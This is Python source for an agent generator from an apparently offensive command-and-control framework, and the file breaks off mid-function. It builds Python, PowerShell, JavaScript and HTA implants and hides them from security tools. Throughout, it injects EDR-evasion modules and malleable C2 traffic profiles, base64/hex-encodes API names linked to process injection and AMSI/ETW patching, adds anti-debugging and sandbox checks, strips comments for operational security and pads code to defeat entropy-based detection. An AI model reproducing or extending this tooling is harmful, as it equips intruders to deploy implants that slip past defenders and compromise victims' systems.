#!/usr/bin/env python3
"""
Agent Generator - Creates agents for different platforms
"""

import os
import sys
import shutil
import random
import string
import hashlib
import struct
from pathlib import Path

from evasion import EvasionConfig, get_all_evasion_code
from patterns import PatternProvider


class AgentGenerator:
    """Generates agents for multiple platforms"""

    def __init__(self, output_dir: str = "output", patterns: str = "default"):
        self.output_dir = Path(output_dir)
        self.templates_dir = Path("templates")
        self.output_dir.mkdir(exist_ok=True)
        self.patterns = PatternProvider(patterns)
        self._evasion_windows = self._load_evasion_module('evasion_windows.py')
        self._evasion_linux = self._load_evasion_module('evasion_linux.py')
        self._evasion_macos = self._load_evasion_module('evasion_macos.py')
        self._evasion_ps_code = self._load_evasion_module('evasion_windows.ps1')
        self._malleable_profiles = self._load_malleable_profiles()
        self._morphing_engine = self._load_morphing_engine()

    def _load_morphing_engine(self):
        try:
            sys.path.insert(0, str(self.templates_dir))
            import morphing_engine
            return morphing_engine
        except ImportError:
            return None

    def _load_evasion_module(self, filename):
        """Load evasion module source code"""
        path = self.templates_dir / filename
        if path.exists():
            with open(path, 'r') as f:
                return f.read()
        return ''

    def _load_malleable_profiles(self):
        """Load malleable C2 profiles"""
        try:
            sys.path.insert(0, str(self.templates_dir))
            from malleable_profiles import get_profile, generate_http_headers, generate_ws_headers, generate_uris, get_profile_names
            return {
                'get_profile': get_profile,
                'generate_http_headers': generate_http_headers,
                'generate_ws_headers': generate_ws_headers,
                'generate_uris': generate_uris,
                'get_profile_names': get_profile_names,
            }
        except ImportError:
            return None

    def random_string(self, length: int = 8) -> str:
        return self.patterns.random_string(length)

    def random_var_name(self) -> str:
        return self.patterns.random_var_name()

    def generate_junk_code(self) -> str:
        return self.patterns.random_junk()

    def calculate_shannon_entropy(self, data: str) -> float:
        """Calculate Shannon entropy of data (EDR evasion metric)"""
        import math
        if not data:
            return 0.0

        entropy = 0.0
        byte_counts = {}

        for byte in data.encode():
            byte_counts[byte] = byte_counts.get(byte, 0) + 1

        data_len = len(data.encode())
        for count in byte_counts.values():
            probability = count / data_len
            entropy -= probability * math.log2(probability)

        return entropy

    def reduce_entropy(self, content: str) -> str:
        """Advanced entropic obfuscation to evade EDR statistical analysis

        Normal code entropy: ~4.5-6.5
        Encrypted/obfuscated code: ~7.5-8.0
        Target: Keep below 6.5 to appear as normal, well-structured code

        Techniques:
        1. Low-entropy variable padding (common English words)
        2. Realistic function stubs that look like utility code
        3. String constant pools that dilute high-entropy sections
        4. Iterative reduction until target entropy is reached
        """
        current_entropy = self.calculate_shannon_entropy(content)

        if current_entropy < 6.5:
            return content

        padding_words = [
            'data', 'result', 'value', 'info', 'config', 'option', 'param', 'item',
            'handler', 'manager', 'service', 'process', 'buffer', 'context', 'state',
            'import', 'return', 'class', 'function', 'method', 'object', 'string',
            'status', 'error', 'message', 'request', 'response', 'client', 'server',
            'connection', 'timeout', 'retry', 'interval', 'counter', 'length', 'index',
        ]

        # Realistic code patterns that look like legitimate utility functions
        realistic_stubs = [
            'def validate_{w1}({w2}):\n    if {w2} is None:\n        return False\n    return True',
            'def format_{w1}({w2}):\n    return str({w2}).strip()',
            'def get_{w1}_count({w2}):\n    return len({w2}) if {w2} else 0',
            '{w1}_{w2} = "{w3}"',
            '{w1}_list = ["{w2}", "{w3}", "{w4}"]',
            'DEFAULT_{w1} = {num}',
            'MAX_{w1}_SIZE = {num}',
            '{w1}_enabled = True',
            '{w1}_timeout = {num}',
        ]

        lines = content.split('\n')

        # Iteratively add padding until entropy drops below target
        iteration = 0
        while current_entropy >= 6.5 and iteration < 5:
            padding_vars = []
            num_padding = random.randint(8, 15)

            for _ in range(num_padding):
                w1, w2, w3, w4 = [random.choice(padding_words) for _ in range(4)]
                num = random.randint(1, 10000)
                template = random.choice(realistic_stubs)
                padding = template.format(w1=w1, w2=w2, w3=w3, w4=w4, num=num)
                padding_vars.append(padding)

            # Distribute padding throughout the file, not just at top
            safe_positions = []
            for i, line in enumerate(lines):
                if i > 10 and i < len(lines) - 5:
                    stripped = line.strip()
                    if stripped == '' or (stripped.startswith('def ') and not stripped.startswith('def _')):
                        safe_positions.append(i)

            if safe_positions:
                insert_positions = random.sample(safe_positions, min(len(padding_vars), len(safe_positions)))
                for pos, padding in zip(sorted(insert_positions, reverse=True), padding_vars):
                    lines.insert(pos, padding)
            else:
                insert_point = 5
                for padding in padding_vars:
                    lines.insert(insert_point, padding)
                    insert_point += 1

            content = '\n'.join(lines)
            lines = content.split('\n')
            current_entropy = self.calculate_shannon_entropy(content)
            iteration += 1

        new_entropy = self.calculate_shannon_entropy(content)
        print(f"[*] Entropic obfuscation: {current_entropy:.2f} -> {new_entropy:.2f} ({iteration} passes)")

        return content

    def reduce_entropy_with_syntax(self, content: str, language: str) -> str:
        """Reduce Shannon entropy using language-appropriate padding statements"""
        current_entropy = self.calculate_shannon_entropy(content)

        if current_entropy < 6.8:
            return content

        padding_words = self.patterns.padding_words

        padding_vars = []
        for _ in range(random.randint(10, 20)):
            var_name = random.choice(padding_words) + '_' + random.choice(padding_words)
            val = random.choice(padding_words)

            if language == 'powershell':
                padding_vars.append(f'${var_name} = "{val}"')
            elif language == 'javascript':
                padding_vars.append(f'const {var_name} = "{val}";')
            elif language == 'vbscript':
                padding_vars.append(f'Dim {var_name} : {var_name} = "{val}"')

        lines = content.split('\n')
        insert_point = min(5, len(lines))
        for padding in padding_vars:
            lines.insert(insert_point, padding)
            insert_point += 1

        content = '\n'.join(lines)

        new_entropy = self.calculate_shannon_entropy(content)
        print(f"[*] Entropy reduction ({language}): {current_entropy:.2f} -> {new_entropy:.2f}")

        return content

    def _prepare_python_evasion(self, evasion_code=None, target_os='windows') -> str:
        """Prepare evasion code for injection into Python agents.
        Wraps the evasion module and calls init_evasion() at startup."""
        if evasion_code is None:
            evasion_code = self._evasion_windows
        if not evasion_code:
            return ''

        # Pre-strip docstrings from evasion code to avoid obfuscation pipeline issues
        import re
        clean_code = re.sub(r'"""[\s\S]*?"""', 'pass', evasion_code)
        clean_code = re.sub(r"'''[\s\S]*?'''", 'pass', clean_code)
        # Remove blank lines left behind
        clean_code = '\n'.join(line for line in clean_code.split('\n') if line.strip() or not line)

        # Rename suspicious parameter/variable names in evasion code
        import re as _re
        suspicious_identifiers = {
            'shellcode': self.random_var_name(),
            'payload_func': self.random_var_name(),
            'payload': self.random_var_name(),
            'inject_apc': self.random_var_name(),
            'callback_exec': self.random_var_name(),
            'hollow_process': self.random_var_name(),
            'fiber_exec': self.random_var_name(),
            'module_stomp': self.random_var_name(),
            'shellcode_fluctuation': self.random_var_name(),
        }
        for original, replacement in suspicious_identifiers.items():
            clean_code = _re.sub(r'\b' + _re.escape(original) + r'\b', replacement, clean_code)

        # Replace kernel32.SuspiciousAPI with getattr(kernel32, decoded_name) pattern
        # Sort by length descending to prevent partial matches (VirtualAllocEx before VirtualAlloc)
        kernel_apis = ['VirtualAllocEx', 'VirtualAlloc', 'VirtualProtect',
                       'WriteProcessMemory', 'CreateProcessW', 'OpenProcess',
                       'CreateToolhelp32Snapshot', 'QueueUserAPC', 'ResumeThread',
                       'GetProcAddress', 'CreateFileW', 'CreateFileMappingW',
                       'MapViewOfFile', 'UnmapViewOfFile', 'SetFileTime',
                       'GetFileTime', 'TerminateProcess']
        kernel_apis.sort(key=len, reverse=True)
        for api in kernel_apis:
            encoded_hex = api.encode().hex()
            clean_code = clean_code.replace(
                f'kernel32.{api}',
                f'getattr(kernel32, bytes.fromhex("{encoded_hex}").decode())'
            )

        # Obfuscate suspicious Windows API names that AV/YARA signatures look for
        # Replace string literals containing API names with runtime-decoded versions
        api_names_to_hide = [
            'VirtualAlloc', 'VirtualAllocEx', 'VirtualProtect', 'WriteProcessMemory',
            'CreateRemoteThread', 'NtAllocateVirtualMemory', 'NtProtectVirtualMemory',
            'NtWriteVirtualMemory', 'NtCreateThreadEx', 'NtMapViewOfSection',
            'NtCreateSection', 'NtOpenSection', 'NtOpenProcess', 'QueueUserAPC',
            'CreateProcessW', 'OpenProcess', 'AmsiScanBuffer', 'EtwEventWrite',
            'NtTraceEvent', 'NtTraceControl', 'RtlAddVectoredExceptionHandler',
            'NtGetContextThread', 'NtSetContextThread', 'CreateToolhelp32Snapshot',
            'Process32First', 'Process32Next', 'GetProcAddress', 'LoadLibrary',
            'shellcode', 'inject', 'payload',
        ]
        import base64 as _b64
        for api in api_names_to_hide:
            # Replace 'APIName' and b'APIName' with runtime-decoded versions
            encoded = _b64.b64encode(api.encode()).decode()
            # For string arguments in GetProcAddress etc: b'APIName' -> __import__('base64').b64decode(b'...')
            clean_code = clean_code.replace(f"b'{api}'", f"__import__('base64').b64decode(b'{encoded}')")
            # For string references in comments/variable names, use a hex decode
            if f"'{api}'" in clean_code:
                clean_code = clean_code.replace(f"'{api}'", f"bytes.fromhex('{api.encode().hex()}').decode()")

        # Indent evasion code TWO levels: one for the function, one for the try block
        lines = clean_code.split('\n')
        indented = '\n'.join('        ' + line if line.strip() else '' for line in lines)

        # Platform guard depends on target OS
        if target_os == 'windows':
            platform_check = "if _esys.platform != 'win32': return"
        elif target_os == 'linux':
            platform_check = "if _esys.platform != 'linux': return"
        elif target_os == 'macos':
            platform_check = "if _esys.platform != 'darwin': return"
        else:
            platform_check = "pass"

        wrapper = f'''
# --- EDR Evasion Module ---
def _run_evasion():
    import sys as _esys
    {platform_check}
    try:
{indented}
        init_evasion()
    except Exception:
        pass

_run_evasion()
del _run_evasion
# --- End Evasion Module ---

'''
        return wrapper

    def _inject_malleable_profile(self, content: str, transport: str) -> str:
        """Replace default HTTP headers and URIs with malleable C2 profile data"""
        if not self._malleable_profiles:
            return content

        # Pick a random profile for each agent (polymorphic traffic)
        profile_names = self._malleable_profiles['get_profile_names']()
        profile_name = random.choice(profile_names)
        profile = self._malleable_profiles['get_profile'](profile_name)

        if transport in ('http', 'https'):
            headers = self._malleable_profiles['generate_http_headers'](profile_name)
            uris = self._malleable_profiles['generate_uris'](profile_name)

            # Replace User-Agent
            old_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
            content = content.replace(old_ua, headers.get('User-Agent', old_ua))

            # Replace URIs
            content = content.replace('/submit-form', uris['register'])
            content = content.replace('/api/v1/update', uris['checkin'])
            content = content.replace('/upload', uris['results'])
            content = content.replace('/health', uris['heartbeat'])

            # Replace Content-Type
            content = content.replace(
                'application/x-www-form-urlencoded',
                profile.get('content_type', 'application/json')
            )

            print(f"[*] Traffic profile: {profile.get('name', profile_name)}")

        elif transport == 'websocket':
            ws_headers = self._malleable_profiles['generate_ws_headers'](profile_name)
            # Replace WS headers dict in the template
            old_ws = "WS_HEADERS = {\n    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',"
            new_ws = "WS_HEADERS = {\n    'User-Agent': '" + ws_headers.get('User-Agent', '') + "',"
            content = content.replace(old_ws, new_ws)

            # Replace Origin header
            for key, value in ws_headers.items():
                if key == 'Origin':
                    old_origin = f"'Origin': f'http://{{SERVER_HOST}}',"
                    new_origin = f"'Origin': '{value}',"
                    content = content.replace(old_origin, new_origin)

            print(f"[*] WS traffic profile: {profile.get('name', profile_name)}")

        return content

    def _prepare_powershell_evasion(self) -> str:
        """Prepare evasion code for PowerShell agents"""
        if not self._evasion_ps_code:
            return ''
        return f'''
# --- EDR Evasion Module ---
try {{
{self._evasion_ps_code}
    Init-Evasion
}} catch {{}}
# --- End Evasion Module ---

'''

    def strip_comments_and_docstrings(self, content: str) -> str:
        """Remove all comments and docstrings for OPSEC"""
        import re
        lines = content.split('\n')
        cleaned_lines = []
        in_multiline_string = False
        multiline_char = None

        for line in lines:
            stripped = line.lstrip()

            # Skip shebang
            if stripped.startswith('#!'):
                cleaned_lines.append(line)
                continue

            # Handle multiline strings (docstrings)
            if '"""' in stripped or "'''" in stripped:
                # Count quotes
                triple_double = stripped.count('"""')
                triple_single = stripped.count("'''")

                if triple_double > 0:
                    if triple_double % 2 == 1:
                        in_multiline_string = not in_multiline_string
                        multiline_char = '"'
                    # Skip docstring lines
                    if in_multiline_string or (triple_double >= 2 and not line.strip().startswith('"""')):
                        continue
                    if triple_double >= 2:
                        continue

                if triple_single > 0:
                    if triple_single % 2 == 1:
                        in_multiline_string = not in_multiline_string
                        multiline_char = "'"
                    if in_multiline_string or (triple_single >= 2 and not line.strip().startswith("'''")):
                        continue
                    if triple_single >= 2:
                        continue

            # Skip lines inside multiline strings
            if in_multiline_string:
                continue

            # Remove inline comments (but preserve strings with #)
            if '#' in line:
                # Simple approach: remove everything after # if not in a string
                # This is a basic implementation
                in_string = False
                string_char = None
                new_line = []
                for i, char in enumerate(line):
                    if char in ['"', "'"] and (i == 0 or line[i-1] != '\\'):
                        if not in_string:
                            in_string = True
                            string_char = char
                        elif char == string_char:
                            in_string = False
                            string_char = None
                    if char == '#' and not in_string:
                        break
                    new_line.append(char)
                line = ''.join(new_line).rstrip()

            if line.strip():  # Keep non-empty lines
                cleaned_lines.append(line)

        return '\n'.join(cleaned_lines)

    def obfuscate_strings(self, content: str) -> str:
        """Advanced polymorphic obfuscation with EDR evasion"""
        import re

        # Generate unique identifiers for this agent
        func_mappings = {
            'execute_command': self.random_var_name(),
            'get_metadata': self.random_var_name(),
            'simple_encrypt': self.random_var_name(),
            'simple_decrypt': self.random_var_name(),
            'connect_to_server': self.random_var_name(),
            'socks_proxy_handler': self.random_var_name(),
            'heartbeat': self.random_var_name(),
            'calculate_sleep_time': self.random_var_name(),
            'patch_amsi': self.random_var_name(),
            'patch_etw': self.random_var_name(),
            'SyscallResolver': self.random_var_name(),
            'inject_shellcode': self.random_var_name(),
            'obfuscated_sleep': self.random_var_name(),
            'find_target_process': self.random_var_name(),
            'get_image_regions': self.random_var_name(),
            'StreamingSleepObfuscator': self.random_var_name(),
            'http_request': self.random_var_name(),
            'register_agent': self.random_var_name(),
            'checkin': self.random_var_name(),
            'send_results': self.random_var_name(),
            'process_commands': self.random_var_name(),
            'upgrade_to_websocket': self.random_var_name(),
        }

        # Build combined regex for function names (single pass)
        # Exclude matches inside string literals to avoid corrupting protocol type values
        # e.g. 'checkin' and 'heartbeat' must stay as string literals for the server protocol
        func_pattern = re.compile(r"(?<!['\"])\b(" + '|'.join(re.escape(k) for k in func_mappings) + r")\b(?!['\"])")
        content = func_pattern.sub(lambda m: func_mappings[m.group(0)], content)

        # Randomize variable names in key areas (combined into two passes)
        var_replacements = {
            'metadata': self.random_var_name(),
            'message': self.random_var_name(),
            'command': self.random_var_name(),
            'output': self.random_var_name(),
            'encrypted': self.random_var_name(),
            'decrypted': self.random_var_name(),
            'websocket': self.random_var_name(),
            'syscall_resolver': self.random_var_name(),
            'image_regions': self.random_var_name(),
            'watcher_thread': self.random_var_name(),
            'wake_event': self.random_var_name(),
        }
        # Exclude matches inside string literals to preserve dict keys like 'command', 'output'
        # while still renaming all code-level variable references (args, subscripts, etc.)
        var_pattern = re.compile(r"(?<!['\"])\b(" + '|'.join(re.escape(k) for k in var_replacements) + r")\b(?!['\"])")
        content = var_pattern.sub(lambda m: var_replacements[m.group(1)], content)

        # Obfuscate import names (EDR evasion)
        import_aliases = {
            'websockets': self.random_var_name(),
            'subprocess': self.random_var_name(),
            'platform': self.random_var_name(),
            'getpass': self.random_var_name(),
        }
        for original, alias in import_aliases.items():
            # Replace 'import X' with 'import X as alias' (both top-level and local/indented)
            content = re.sub(rf'^(\s*)(import {original})\s*$', rf'\g<1>import {original} as {alias}', content, flags=re.MULTILINE)
            # Replace usages of the module name (e.g., platform.system())
            content = re.sub(rf'\b{original}\.', f'{alias}.', content)

        # Obfuscate string literals (EDR evasion)
        strings_to_obfuscate = [
            ('register', 'type'),
            ('checkin', 'type'),
            ('command', 'type'),
            ('response', 'type'),
            ('heartbeat', 'type'),
        ]

        for string_val, context in strings_to_obfuscate:
            if context == 'type':
                # Encode strings using different methods randomly
                encoding_type = random.choice(self.patterns.string_encodings)

                if encoding_type == 'base64':
                    encoded = __import__('base64').b64encode(string_val.encode()).decode()
                    replacement = f"__import__('base64').b64decode('{encoded}').decode()"
                elif encoding_type == 'hex':
                    encoded = string_val.encode().hex()
                    replacement = f"bytes.fromhex('{encoded}').decode()"
                elif encoding_type == 'reverse':
                    reversed_str = string_val[::-1]
                    replacement = f"'{reversed_str}'[::-1]"
                elif encoding_type == 'xor':
                    key = random.randint(1, 255)
                    xored = ''.join([chr(ord(c) ^ key) for c in string_val])
                    encoded = __import__('base64').b64encode(xored.encode()).decode()
                    replacement = f"''.join([chr(ord(c)^{key}) for c in __import__('base64').b64decode('{encoded}').decode()])"

                # Replace 'register' strings with obfuscated version
                content = content.replace(f"'{string_val}'", replacement)

        # Insert junk code only at very safe module-level positions
        # To avoid breaking code structure, insert only after complete function definitions
        lines = content.split('\n')
        safe_positions = []

        # Find positions right before function definitions (def keyword at start of line)
        for i, line in enumerate(lines):
            if i > 20 and i < len(lines) - 20:
                # Only insert before 'async def' or 'def' at module level (no indent)
                if line.startswith('def ') or line.startswith('async def '):
                    safe_positions.append(i)

        # Insert minimal junk code
        num_insertions = min(2, len(safe_positions))
        if safe_positions and num_insertions > 0:
            insert_positions = random.sample(safe_positions, num_insertions)
            for pos in sorted(insert_positions, reverse=True):
                # Only insert simple variable assignments
                junk = f"{self.random_var_name()} = {random.randint(0, 1000)}"
                lines.insert(pos, junk)

        content = '\n'.join(lines)

        # Add anti-debugging checks (EDR evasion)
        check_func = self.random_var_name()
        anti_debug = f'''
def {check_func}():
    import sys as _sys_check
    if hasattr(_sys_check, 'gettrace') and _sys_check.gettrace() is not None:
        _sys_check.exit(1)
    return True

{check_func}()
'''
        # Insert near the top
        content = content.replace('#!/usr/bin/env python3', '#!/usr/bin/env python3\n' + anti_debug)

        # Add sandbox/VM detection (delay rather than exit to avoid killing agent on real VMs)
        env_func = self.random_var_name()
        delay_var = self.random_var_name()
        sandbox_check = f'''
def {env_func}():
    import os as _os_env
    import time as _time_env
    {delay_var} = 0
    try:
        cpu_count = _os_env.cpu_count() or 1
        if cpu_count < 2:
            {delay_var} += 30
    except Exception:
        pass
    try:
        known_procs = ['vmsrvc', 'vmusrvc', 'vboxtray', 'vmtoolsd', 'wireshark', 'procmon', 'x64dbg', 'ollydbg', 'ida']
        if hasattr(_os_env, 'popen'):
            ps_out = _os_env.popen('tasklist 2>nul || ps aux 2>/dev/null').read().lower()
            for proc in known_procs:
                if proc in ps_out:
                    {delay_var} += 15
                    break
    except Exception:
        pass
    if {delay_var} > 0:
        _time_env.sleep({delay_var})

{env_func}()
'''
        content = content.replace('#!/usr/bin/env python3', '#!/usr/bin/env python3\n' + sandbox_check)

        # Strip all comments and docstrings for OPSEC
        content = self.strip_comments_and_docstrings(content)

        # Apply entropy reduction (EK47 technique) to evade EDR
        content = self.reduce_entropy(content)

        return content

    def obfuscate_powershell(self, content: str) -> str:
        """Polymorphic obfuscation for PowerShell agents"""
        import re
        import base64

        # 1. Strip comments: block comments <# ... #> then line comments #
        content = re.sub(r'<#.*?#>', '', content, flags=re.DOTALL)
        cleaned_lines = []
        for line in content.split('\n'):
            in_string = False
            string_char = None
            new_line = []
            i = 0
            while i < len(line):
                ch = line[i]
                if ch in ('"', "'") and (i == 0 or line[i-1] != '`'):
                    if not in_string:
                        in_string = True
                        string_char = ch
                    elif ch == string_char:
                        in_string = False
                        string_char = None
                if ch == '#' and not in_string:
                    break
                new_line.append(ch)
                i += 1
            cleaned_lines.append(''.join(new_line).rstrip())
        content = '\n'.join(line for line in cleaned_lines if line.strip())

        # 2. String encode protocol strings with Base64
        ps_strings = ['register', 'command', 'response', 'heartbeat', 'checkin']
        for s in ps_strings:
            encoded = base64.b64encode(s.encode()).decode()
            replacement = f"([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{encoded}')))"
            content = content.replace(f'"{s}"', replacement)

        # 3. Function rename
        func_map = {
            'Invoke-XOREncryption': f'Invoke-{self.random_string(8)}',
            'Invoke-XORDecryption': f'Invoke-{self.random_string(8)}',
            'Get-SystemMetadata': f'Get-{self.random_string(8)}',
            'Invoke-Command': f'Invoke-{self.random_string(8)}',
            'Start-Agent': f'Start-{self.random_string(8)}',
            'Invoke-PatchAmsi': f'Invoke-{self.random_string(8)}',
            'Invoke-PatchEtw': f'Invoke-{self.random_string(8)}',
            'New-SyscallResolver': f'New-{self.random_string(8)}',
            'Invoke-Inject': f'Invoke-{self.random_string(8)}',
            'Invoke-SleepObfuscation': f'Invoke-{self.random_string(8)}',
            'Find-TargetProcess': f'Find-{self.random_string(8)}',
            'Get-ImageRegions': f'Get-{self.random_string(8)}',
            'Start-SleepWatcher': f'Start-{self.random_string(8)}',
        }
        for original, replacement in func_map.items():
            pattern = re.compile(r'(?<!\w)' + re.escape(original) + r'(?!\w)')
            content = pattern.sub(replacement, content)

        # 4. Variable rename (sorted by length desc to prevent partial replacement)
        var_map = {}
        ps_vars = [
            '$RECONNECT_DELAY', '$metadata', '$registerMsg', '$encrypted',
            '$decrypted', '$buffer', '$received', '$response', '$output',
            '$windowcode', '$uri', '$ws', '$ct', '$segment', '$task',
            '$bytes', '$hwnd',
            '$syscallResolver', '$imageRegions', '$watcherThread', '$wakeEvent'
        ]
        for v in ps_vars:
            var_map[v] = '$' + self.random_var_name()
        # Sort by length desc
        sorted_vars = sorted(var_map.items(), key=lambda x: len(x[0]), reverse=True)
        # Exclusions
        exclude_vars = {'$env:', '$PID', '$true', '$false', '$null'}
        for original, replacement in sorted_vars:
            # Use regex that won't match $env: prefix or other exclusions
            escaped = re.escape(original)
            pattern = re.compile(escaped + r'(?![a-zA-Z0-9_])')
            content = pattern.sub(replacement, content)

        # 5. Junk code before function declarations
        lines = content.split('\n')
        func_positions = [i for i, line in enumerate(lines) if line.strip().startswith('function ')]
        num_junk = min(random.randint(2, 3), len(func_positions))
        if func_positions and num_junk > 0:
            positions = random.sample(func_positions, num_junk)
            for pos in sorted(positions, reverse=True):
                junk_var = '$' + self.random_var_name()
                junk_type = random.choice([
                    f'{junk_var} = Get-Random -Minimum 0 -Maximum 1000',
                    f'{junk_var} = [System.DateTime]::Now.Ticks',
                    f'{junk_var} = [System.Environment]::TickCount',
                ])
                lines.insert(pos, junk_type)
        content = '\n'.join(lines)

        # 6. Entropy reduce
        content = self.reduce_entropy_with_syntax(content, 'powershell')

        return content

    def obfuscate_javascript(self, content: str) -> str:
        """Polymorphic obfuscation for JavaScript agents"""
        import re
        import base64

        # 1. Strip comments: block /* ... */ then line //
        content = re.sub(r'/\*.*?\*/', '', content, flags=re.DOTALL)
        cleaned_lines = []
        for line in content.split('\n'):
            in_string = False
            string_char = None
            new_line = []
            i = 0
            while i < len(line):
                ch = line[i]
                if ch in ("'", '"', '`') and (i == 0 or line[i-1] != '\\'):
                    if not in_string:
                        in_string = True
                        string_char = ch
                    elif ch == string_char:
                        in_string = False
                        string_char = None
                if i < len(line) - 1 and line[i] == '/' and line[i+1] == '/' and not in_string:
                    break
                new_line.append(ch)
                i += 1
            cleaned_lines.append(''.join(new_line).rstrip())
        content = '\n'.join(line for line in cleaned_lines if line.strip())

        # 2. String encode protocol strings with Buffer.from base64
        js_strings = ['register', 'command', 'response', 'heartbeat', 'checkin']
        for s in js_strings:
            encoded = base64.b64encode(s.encode()).decode()
            replacement = f"Buffer.from('{encoded}', 'base64').toString()"
            content = content.replace(f"'{s}'", replacement)

        # 3. Function rename
        func_map = {
            'simpleEncrypt': self.random_var_name(),
            'simpleDecrypt': self.random_var_name(),
            'getMetadata': self.random_var_name(),
            'executeCommand': self.random_var_name(),
            'connectToC2': self.random_var_name(),
        }
        for original, replacement in func_map.items():
            content = re.sub(r'\b' + re.escape(original) + r'\b', replacement, content)

        # 4. Variable rename (skip output/response - conflict with JSON property keys)
        js_vars = [
            'RECONNECT_DELAY', 'registerMsg', 'heartbeatInterval',
            'dataBuffer', 'encrypted', 'decrypted', 'uri'
        ]
        var_map = {}
        for v in js_vars:
            var_map[v] = self.random_var_name()
        sorted_vars = sorted(var_map.items(), key=lambda x: len(x[0]), reverse=True)
        for original, replacement in sorted_vars:
            content = re.sub(r'\b' + re.escape(original) + r'\b', replacement, content)

        # 5. Junk code before function/async function lines
        lines = content.split('\n')
        func_positions = [i for i, line in enumerate(lines)
                         if line.strip().startswith('function ') or line.strip().startswith('async function')]
        num_junk = min(random.randint(2, 3), len(func_positions))
        if func_positions and num_junk > 0:
            positions = random.sample(func_positions, num_junk)
            for pos in sorted(positions, reverse=True):
                junk_var = self.random_var_name()
                junk_type = random.choice([
                    f'const {junk_var} = Math.floor(Math.random() * 1000);',
                    f'const {junk_var} = Date.now() % 1000;',
                    f'const {junk_var} = process.pid || 0;',
                ])
                lines.insert(pos, junk_type)
        content = '\n'.join(lines)

        # 6. Entropy reduce
        content = self.reduce_entropy_with_syntax(content, 'javascript')

        return content

    def obfuscate_hta(self, content: str) -> str:
        """Polymorphic obfuscation for HTA (VBScript) agents"""
        import re
        import base64

        # 1. Extract VBScript block from HTML wrapper
        vbs_start_tag = '<script language="VBScript">'
        vbs_end_tag = '</script>'
        vbs_start = content.find(vbs_start_tag)
        vbs_end = content.find(vbs_end_tag, vbs_start)
        if vbs_start < 0 or vbs_end < 0:
            return content

        html_preamble = content[:vbs_start + len(vbs_start_tag)]
        vbs_code = content[vbs_start + len(vbs_start_tag):vbs_end]
        html_postamble = content[vbs_end:]

        # 2. Strip VBScript comments (single-quote outside strings)
        cleaned_lines = []
        for line in vbs_code.split('\n'):
            in_string = False
            new_line = []
            for ch in line:
                if ch == '"':
                    in_string = not in_string
                if ch == "'" and not in_string:
                    break
                new_line.append(ch)
            result = ''.join(new_line).rstrip()
            if result.strip():
                cleaned_lines.append(result)
        vbs_code = '\n'.join(cleaned_lines)

        # 3. Inject decoder function (Chr-based string reconstruction)
        decoder_name = 'Fn' + self.random_string(8)
        decoder_func = f'''
        Function {decoder_name}(s)
            Dim arr, i, result
            arr = Split(s, ",")
            result = ""
            For i = 0 To UBound(arr)
                result = result & Chr(CInt(arr(i)))
            Next
            {decoder_name} = result
        End Function
'''
        # Insert decoder at top of VBS block
        vbs_code = decoder_func + vbs_code

        # 4. String encode - convert string literals to Chr() decoder calls
        # Process longer strings first to avoid partial matches
        # Handle VBS triple-quote patterns: """string""" -> """" & Decoder("ords") & """"
        vbs_protocol_strings = [
            'registered', 'checkin_ack', 'register', 'command', 'response',
            'heartbeat', 'checkin', 'agent_id', 'metadata', 'hostname',
            'username', 'domain', 'type', 'output', 'kill'
        ]
        vbs_protocol_strings.sort(key=len, reverse=True)

        for s in vbs_protocol_strings:
            ords = ','.join(str(ord(c)) for c in s)
            # Triple-quote pattern: """string""" (VBS in HTA doubled quotes)
            triple_pattern = '"""' + s + '"""'
            triple_replacement = '"""" & ' + decoder_name + '("' + ords + '") & """"'
            vbs_code = vbs_code.replace(triple_pattern, triple_replacement)
            # Standalone double-quote pattern: "string"
            standalone_pattern = '"' + s + '"'
            standalone_replacement = decoder_name + '("' + ords + '")'
            vbs_code = vbs_code.replace(standalone_pattern, standalone_replacement)

        # 5. Function rename (case-insensitive, exclude Window_OnLoad)
        func_map = {
            'XOREncrypt': self.random_var_name(),
            'XORDecrypt': self.random_var_name(),
            'Base64Encode': self.random_var_name(),
            'Base64Decode': self.random_var_name(),
            'Stream_StringToBinary': self.random_var_name(),
            'Stream_BinaryToString': self.random_var_name(),
            'GetMetadata': self.random_var_name(),
            'ExecuteCommand': self.random_var_name(),
            'PollC2': self.random_var_name(),
            'HandleResponse': self.random_var_name(),
            decoder_name: self.random_var_name(),
        }
        # Rename decoder_name itself
        actual_decoder_new = func_map[decoder_name]
        for original, replacement in func_map.items():
            pattern = re.compile(r'\b' + re.escape(original) + r'\b', re.IGNORECASE)
            vbs_code = pattern.sub(replacement, vbs_code)

        # Fix setTimeout string reference: "PollC2" was already renamed in code,
        # but the string "PollC2" in window.setTimeout needs updating
        poll_new_name = func_map['PollC2']
        # The setTimeout uses a string reference like: window.setTimeout "PollC2", 5000
        # After function rename, the string literal "PollC2" won't have been caught by \b regex
        # because it's inside quotes. Check if original string still exists.
        vbs_code = vbs_code.replace('"PollC2"', f'"{poll_new_name}"')
        # Case-insensitive version
        vbs_code = re.sub(r'"PollC2"', f'"{poll_new_name}"', vbs_code, flags=re.IGNORECASE)

        # 6. Variable rename (case-insensitive, sorted by length desc)
        vbs_vars = [
            'g_AgentId', 'g_C2Url', 'wshNetwork', 'wshShell', 'oExec',
            'payload', 'encrypted', 'responseText', 'decrypted', 'jsonStr',
            'errOutput', 'resultPayload', 'encResult', 'oXML', 'oNode',
            'BinaryStream', 'idStart', 'idEnd', 'cmdStart', 'cmdEnd'
        ]
        var_map = {}
        for v in vbs_vars:
            var_map[v] = self.random_var_name()
        sorted_vars = sorted(var_map.items(), key=lambda x: len(x[0]), reverse=True)
        for original, replacement in sorted_vars:
            pattern = re.compile(r'\b' + re.escape(original) + r'\b', re.IGNORECASE)
            vbs_code = pattern.sub(replacement, vbs_code)

        # 7. Junk code before Function/Sub declarations
        lines = vbs_code.split('\n')
        func_positions = [i for i, line in enumerate(lines)
                         if line.strip().lower().startswith('function ') or line.strip().lower().startswith('sub ')]
        # Exclude the decoder function we just injected (first function)
        if func_positions:
            func_positions = func_positions[1:]
        num_junk = min(random.randint(2, 3), len(func_positions))
        if func_positions and num_junk > 0:
            positions = random.sample(func_positions, num_junk)
            for pos in sorted(positions, reverse=True):
                junk_var = self.random_var_name()
                junk_type = random.choice([
                    f'        Dim {junk_var} : {junk_var} = Int(Rnd * 1000)',
                    f'        Dim {junk_var} : {junk_var} = Timer',
